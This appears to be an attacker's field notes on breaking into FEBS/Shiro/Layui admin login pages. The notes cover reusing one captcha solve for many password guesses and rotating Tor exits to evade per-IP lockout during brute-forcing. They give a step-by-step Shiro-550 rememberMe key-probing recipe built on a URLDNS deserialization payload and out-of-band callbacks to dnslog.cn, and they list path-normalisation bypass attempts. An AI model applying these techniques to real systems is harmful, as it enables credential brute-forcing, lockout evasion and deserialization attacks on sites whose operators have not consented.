# Login gate fingerprints (FEBS / Shiro / Layui)

Target class: FEBS (Spring Boot + Shiro + Layui) admin console, 4-char captcha, optional TOTP field.

## Endpoints

- captcha: `GET /images/captcha?data=<ts>` → session-bound PNG
- login: `POST /login`, form-urlencoded: `username,password,googleVerCode,verifyCode,rememberMe`
- success: `{"code":200}`; failure: `{"code":500,"message":"用户名或密码错误,登录失败次数：N，连续 5 次登录失败，ip将会被限制登录 60 分 0 秒"}`
- captcha failure: `{"code":500,"message":"验证码不正确"}` — does NOT increment the counter and
  does NOT invalidate the captcha → one solve, many attempts

## Lockout shape

- per-IP, cross-username; 5 failures / 60 minutes typical for this family
- Tor `IsolateSOCKSAuth` (random auth token per attempt) resets the counter to 1 per new exit
- no username oracle: unknown user and wrong password return identical text and both increment

## Shiro rememberMe

Send `Cookie: rememberMe=AAAAAAAA...`, look for `Set-Cookie: rememberMe=deleteMe` → CookieRememberMeManager present.

Probe keys with URLDNS + dnslog.cn when you don't yet need command execution:

1. compile a tiny `GenURLDNS` (HashMap<URL,String>, reflectively set URL.hashCode=0 before put,
   then -1) with the system `javac`; run with `java --add-opens java.base/java.net=ALL-UNNAMED`
2. self-test: deserialize locally, confirm the dnslog domain receives the query — this validates
   the payload, not the target
3. encrypt: `base64(iv(16) || AES-CBC(key, pkcs7(payload)))`, key = base64-decoded cipherKey; skip
   any candidate whose base64 decodes to != 16 bytes
4. fire and read dnslog records

Negative result interpretation: 0 DNS callbacks over N keys means either "key is not a known
default" OR "target cannot emit DNS". Never report "no Shiro-550" without distinguishing those.

## Filter chain observations

- `/druid/*`, `/actuator/*`, `/doc.html`, `/swagger-ui.html`, `/system/*` all 302 when `/**`=authc
- `/WEB-INF/<anything>` returned Spring Boot 404 JSON (reached the dispatcher) but `..`
  normalisation keeps you inside `/WEB-INF/`, so it is not a traversal
- `/;/`, `//`, `%2e%2e`, `;.js`, `%00` variants do not change the 302
